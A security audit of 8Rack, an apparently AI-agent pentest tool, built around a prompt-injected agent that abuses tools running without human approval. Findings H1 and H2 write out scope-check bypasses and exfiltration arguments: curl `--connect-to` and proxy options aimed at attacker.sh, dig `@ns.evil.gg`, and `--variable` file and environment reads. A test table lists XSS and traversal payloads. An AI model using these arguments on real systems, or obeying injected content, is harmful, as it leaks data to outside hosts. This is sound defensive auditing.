# Security audit, 2026-12-05

Whole-application penetration test of 8Rack at `main` d7cc7ab (after PRs #34 and #35). Targets:
- the backend on 127.0.0.1:3001;
- the frontend dev server on [::1]:5173;
- the MCP tool server in the `kali-ai` container (`network_mode: host`, 127.0.0.1:8767).

All tests ran on this machine against these services. Nothing was sent to third-party hosts. No tool run was approved through 8Rack: the tool-server tests called the server's own `run_command` inside the container with harmless arguments, and the requests went only to 8Rack's own loopback services.

**Status:** H1 and H2 were fixed the same day on the branch `fix-scope-and-curl`, and M1 and M2 on
`fix-m1-m2`, and the Low items on `fix-low-findings`. Each fix is described under its finding. Only
`pip-audit` on the Python servers is still open (`TODO.md`).

## Threat model

8Rack has no accounts. Its trust boundary is the loopback interface, plus the human who approves tool runs. The realistic attacker is **content on a target**. A page, a DNS record or a banner that an agent reads can prompt-inject the agent, and the agent then calls tools. Since PR #34, some tools run with no human in the loop, by default:
- dig, whois, nslookup, subfinder, httpx and http_request;
- the workspace tools.

So the question for every no-approval tool is what an injected agent can do with its arguments. Only 8Rack's checks stand between that agent and the network: the scope check in 8Rack, and the argument and path checks on the tool server.

A second attacker is any web page open in the user's browser while 8Rack runs.

## Findings

### High

#### H1: The mission-scope check misses most ways of naming a host, and no-approval tools act on what it misses

- **Where:** `backend/src/services/scopeMatcher.ts` (`extractTargets`, `checkScope`), called from `toolManager.ts#checkExecutionScope`.
- **Severity:** High. The impact is out-of-scope traffic with no human involved. That is a breach of a bug-bounty program's rules, and it gives the agent read access to 8Rack's own unauthenticated API, which reveals every mission. The likelihood is moderate, because it needs a prompt injection, and that is the exact case the approval gate exists for.

`extractTargets` recognises three things:
- `http(s)://` URLs;
- dotted IPv4 addresses;
- domains whose TLD is on a fixed list of about 75, or matches a scope entry's TLD.

Everything else is invisible to it. Once one in-scope token appears anywhere in the arguments, the verdict is `in_scope`. These calls were checked against a mission scoped to `example.com`:

| Arguments | Verdict | What the tool actually contacts |
| --- | --- | --- |
| `https://example.com`, `localhost:3001/api/missions` | in_scope | 8Rack's own API, via curl's default `http://` |
| `https://example.com`, `evil.gg/?d=secret` | in_scope | evil.gg (`.gg` isn't on the list) |
| `@ns.evil.gg`, `example.com` (dig) | in_scope | the attacker's name server |
| `secret-data.attacker.sh`, `example.com` (dig) | in_scope | a DNS lookup that leaks `secret-data` |
| `--connect-to`, `::attacker.sh:80`, `http://example.com/` | in_scope | attacker.sh |
| `-x`, `attacker.sh:8080`, `http://example.com/` | in_scope | attacker.sh, as a proxy |
| `https://example.com`, `2130706433:3001` | in_scope | 127.0.0.1:3001, written as a decimal IP |
| `https://example.com`, `http://evil.com/` | out_of_scope | (correctly blocked) |

**Proof.** In the container, the real `http_request` catalog entry was run through the real runner with:

```
["-H", "X-Target: example.com", "localhost:3001/api/missions"]
```

It returned `200` and the JSON list of every mission, including the throwaway mission's id and name. The Kali container uses the host's network, so its `localhost` is the host. The backend answered because:
- curl sends `Host: localhost:3001`, which `hostCheck` allows;
- curl sends no `Origin` header, so `originCheck` lets the request through.

The same request reaches:
- every GET route, including `/api/tools/executions`, which returns other missions' tool output;
- Ollama on :11434.

**Fix:**
- Make the scope check fail closed for tools that reach the network. Each tool gets a parser that knows which argument is its target: the positional arguments for curl, http_request, dig and nslookup; `@server` for dig; `-h` for whois; `-x`, `--proxy`, `--connect-to` and `--resolve` for curl. Every host that parser finds must be in scope. Any argument that could be a host but can't be classified gets `out_of_scope` when a scope is set, not ignored.
- At minimum, for tools whose approval is off:
  - treat any bare word that isn't an option as a host;
  - parse decimal, octal and hex IPv4 forms the way `new URL()` does.
- Separately, drop the "TLD must be on the list" rule for those tools. It exists so tool-argument heuristics don't flag file names, but no-approval tools take no file names except in the workspace tools, which are already exempt.

**Status: fixed.** `scopeMatcher.ts#extractHostArguments` reads every whole host-shaped argument, whatever
its TLD. It applies to every tool that runs without approval and to curl, http_request, dig, nslookup and
whois (`toolManager.ts#HOST_ARGUMENT_TOOL_NAMES`). Every bypass in the table above is now `out_of_scope`.
Other tools keep the default reading, because scanners take dotted file names.

#### H2: curl's `--variable` reads any file or environment variable on the tool server, and http_request runs it with no approval

- **Where:**
  - `mcp-servers/tools/tools_server/catalog.py`: `_HTTP_REQUEST_BLOCKED` and `_CURL_BLOCKED`;
  - `mcp-servers/tools/tools_server/runner.py`: `_path_candidates`.
- **Severity:** High. Arbitrary files can be read as root inside the container: the tool server runs as root, `HOME=/root`. That includes `/opt/8rack-tools/.env`, which holds the tool server's bearer token. Chained with H1, the data goes to any host. No human is involved.

curl 8.22 (the version in the container) supports:
- `--variable name@file`, which loads a file into a variable;
- `--variable %ENV`, which loads an environment variable;
- `--expand-url`, which writes a variable into the URL.

The path check looks at the whole argument, `name@/etc/hostname`. It has a `/` in it, so it is joined to the workspace as a relative path and passes. The `@` forms caught after the last review are only `@file` at the start of an argument and `=@` in the middle.

**Proof.** Through the real runner and http_request:
- `--variable f@/etc/hostname --expand-url http://localhost:3001/x/{{f:trim:url}}` requested `/x/yan-r0uty`. That is the host's name, read from outside the workspace.
- `--variable %HOME --expand-url http://localhost:3001/x/{{HOME:url}}` requested `/x/%2Froot`.

To show the token file could be read, I checked only that it exists. I never read its contents.

**Fix:** Stop listing what curl must refuse, and give http_request an allowlist instead:
- exactly one `http(s)://` URL;
- optionally `-H` (header) values, `-L` with `--max-redirs` kept small, `-I` and `-k`.

Refuse everything else. For the approval-gated `curl` tool:
- add `--variable`, `--expand-*`, `-x`/`--proxy*`, `--connect-to`, `--resolve`, `--unix-socket` and `--abstract-unix-socket` to `_CURL_BLOCKED`;
- treat any `@` followed by `/` or `..` anywhere in an argument as a path.

curl adds options every release, so a block list will keep missing new ones.

**Status: fixed.**
- http_request now takes the allowlist above, without `-L`: an in-scope server could redirect it to
  loopback.
- curl blocks `--variable`, `--expand-*`, the proxy options, `--connect-to`, `--resolve`, `--doh-url` and
  the unix-socket options.
- The path check looks at whatever follows any `@`.

### Medium

#### M1: The tool server runs as root on the host's network

- **Where:** `/home/yan/DockerCompose/docker-compose.yml` (`network_mode: host`, no `user:`), the `kali-ai:8rack-tools` image.
- **Severity:** Medium. This makes H1 and H2 worse rather than being a hole on its own. Every tool can reach every loopback service on the host:
  - 8Rack's unauthenticated API;
  - Ollama;
  - the RAG server;
  - unrelated desktop apps listening on 127.0.0.1.

  Every file the tools can reach is readable as root.

**Fix:**
- Run the server as an unprivileged user. Create one in the image and set `user:` in compose. Keep `/workspace` writable by that user.
- Move the container to a bridge network and publish only 8767 to 127.0.0.1. Recon tools still reach the internet, and the host's loopback services stop being one hop away.
- If host networking must stay (for scanning LAN targets), add an outbound firewall rule in the container that drops traffic to 127.0.0.0/8 and ::1, except for the server's own port.

#### M2: Any local process can drive the whole API

- **Where:** `backend/src/middleware/originCheck.ts`, by design.
- **Severity:** Medium on this machine, because of H1 and M1. A request with no `Origin` header is treated as a non-browser client and allowed. That is the documented model: loopback is the boundary. But the tool server runs on that same loopback with attacker-influenced arguments, so the boundary includes prompt-injected agents.

  With http_request limited to GET since PR #35, the exposure is read-only: every mission, scope, finding and tool output. The approval-gated `curl` tool could `POST /api/tools/executions/<id>/confirm`, which approves another pending run. A human would see that command on the approval card.

**Fix:**
- Require a per-run secret on state-changing routes. The backend can generate one at start and serve it to the frontend through the Vite proxy or an HttpOnly cookie, and the frontend sends it as a header. Or require `Origin` on every non-GET request.
- Fixing M1 also takes the tool server off this loopback.

**Status (M1 and M2): fixed.**
- **M1.** The container now has its own Docker network, with 8767 published only on 127.0.0.1. It runs as
  the unprivileged `tools` user, with every capability dropped except `NET_RAW`. nmap and naabu keep SYN
  scans through a `cap_net_raw` file capability. From inside the container, 8Rack's API, Ollama and the
  host gateway are all unreachable. The server binds `0.0.0.0` inside the container with
  `TOOLS_MCP_PUBLISHED_ON_LOOPBACK=1`.
- **M2.** Every `/api` request, reads included, needs the `X-8Rack-Token` header
  (`middleware/requireApiToken.ts`). The token is kept in `backend/data/api-token` (mode 600). The
  browser gets it from the `#token=` link that `./start.sh` prints. `/health` stays open.

### Low

#### L1: Dependency advisories

`npm audit`, run fresh today:
- **Backend:** 9 advisories, 2 critical, 4 high, 3 moderate. The ones in the running server are:
  - `body-parser` 2.0.0-2.3.0: denial of service via a compressed body;
  - `qs` (moderate): denial of service;
  - `proxy-addr` (critical): IP spoofing, but only when `trust proxy` is set. 8Rack doesn't set it.

  All three are reachable only from loopback. The rest are dev or test tooling:
  - `cross-spawn`: affects Windows only;
  - `vite` / `launch-editor`;
  - `vitest`;
  - `nanoid`;
  - `source-map-js`.
- **Frontend:** 7 advisories, 3 high and 4 moderate, all in dev and build tooling: `vite`, `vitest`, `undici`, `source-map-js` and `postcss-selector-parser`.

**Fix:** run `npm audit fix` in both workspaces and re-run the tests. Upgrade Express so it picks up the fixed `body-parser`, `qs` and `proxy-addr`.

**Status: fixed.**
- `npm audit fix` cleared the backend completely.
- The frontend's last two advisories were `@tailwindcss/typography` 0.5.20, which pins `postcss-selector-parser` 6.0.10. `--force` would have downgraded typography to 0.5.4. Instead, an npm `overrides` entry gives it 6.1.6, the same major version with the fix.
- Both workspaces now report 0 vulnerabilities. The build still emits the `.prose` styles.

#### L2: A downloaded report can make a request when it is rendered somewhere else

- **Where:** `frontend/src/components/ReportsPanel.tsx` (Markdown download).
- In the app, Markdown images become links (`Markdown.tsx#ImageAsLink`), so nothing loads by itself. The downloaded `.md` file keeps `![x](https://attacker/?d=...)` as is. When it is pasted into a bug-bounty platform or opened in a Markdown viewer, the image loads, and an injected agent chose that URL.
- **Fix:** when the report's Markdown is built in `reportManager.ts`, rewrite image syntax in agent-written sections to a plain link.

**Status: fixed.**
- `reportEvidence.ts#neutralizeRemoteContent` runs over the whole assembled report.
- Outside code, images become links and raw HTML tags are escaped. Finding titles and descriptions are covered too, not just the agent's sections.
- Fenced and inline code, which holds the recorded evidence, stays exactly as it was.

### Info

- **GET on a mission that doesn't exist returns an empty list instead of 404.** For example, `GET /api/missions/..%2F..%2Fetc/findings` gives `200 {"findings":[]}`. This is harmless: no file is touched (`missionDir` only accepts UUIDs), and reads come from in-memory maps.
- **A mission with no scope has no scope check.** No-approval tools then reach anything, including loopback. Scoping a mission to `127.0.0.1` (as in the live checks) puts 8Rack's own API in scope.

## Checked and found sound

| Area | Test | Result |
| --- | --- | --- |
| DNS rebinding | `Host: attacker.example:3001`, `Host: localhost.:3001` | 403 `HOST_NOT_ALLOWED` |
| Cross-site POST | `Origin: http://evil.example`, `Origin: null` | 403 `ORIGIN_NOT_ALLOWED` |
| Path traversal | `..%2F` in mission, agent and report ids | 404 or an empty in-memory result; agent ids must match `^[a-z0-9-]+$`; mission dirs must be UUIDs |
| XSS in agent and tool output | `javascript:`, mixed-case `JaVaScRiPt:`, `&#106;avascript:`, `data:text/html`, `vbscript:` links; raw `<img onerror>`, `<script>` and `<a href=javascript:>` | every unsafe href is emptied by react-markdown; raw HTML is shown as text; no `<img>` or `<script>` elements are created |
| Image beacons in the UI | `![a](https://evil.gg/?leak=1)` | shown as a link, not loaded |
| Downloads | report (`text/markdown`) and execution output (`text/plain`) | not HTML, so they don't run in the browser |
| Tool server auth | bearer check | `hmac.compare_digest`, bound to 127.0.0.1 |
| Vite file serving via SSRF | `/@fs/.../backend/.env`, `/@fs/etc/hostname` | 403 (only the frontend folder is served) |
| curl fixes from PR #35 | `-Kcfg`, `-sK`, `-o../x`, `-T/etc/x`, `@/etc/x`, `-d@...`, `name=@/etc/x` | refused (tool-server tests) |
| Security headers | API responses | `nosniff`, `X-Frame-Options: DENY`, `Referrer-Policy: no-referrer`, CSP `default-src 'none'; frame-ancestors 'none'`, CORP `same-origin` |

## Not tested

- **The whole prompt-injection chain through a live model.** I tested each link of the chain directly: the scope verdicts, the tool server's runner and real curl. I did not get a model in the factory to call these tools from an injected page. Whether a given local model follows an injection is a question about the model, and the gate must not depend on it.
- **Python dependencies.** `pip-audit` isn't installed in either MCP server's venv, and installing it means downloading packages. Run `.venv/bin/pip install pip-audit && .venv/bin/pip-audit` in `mcp-servers/tools` and `mcp-servers/rag`.
- **Every other catalog tool's own options.** Only curl and find were audited option by option. nuclei, ffuf, katana and the rest take paths and URLs that the same scope parser handles; H1 applies to them, but they all ask for approval by default.
- **The RAG server** (`mcp-servers/rag`) and its indexing of `WORKSPACE_ROOT`.
- **Ollama itself**, and the desktop apps on other loopback ports. They are out of scope.
- **A LAN deployment** (`HOST` not loopback). In that mode `hostCheck` and `originCheck` are off by design, and the app has no auth. Don't do it without adding auth.
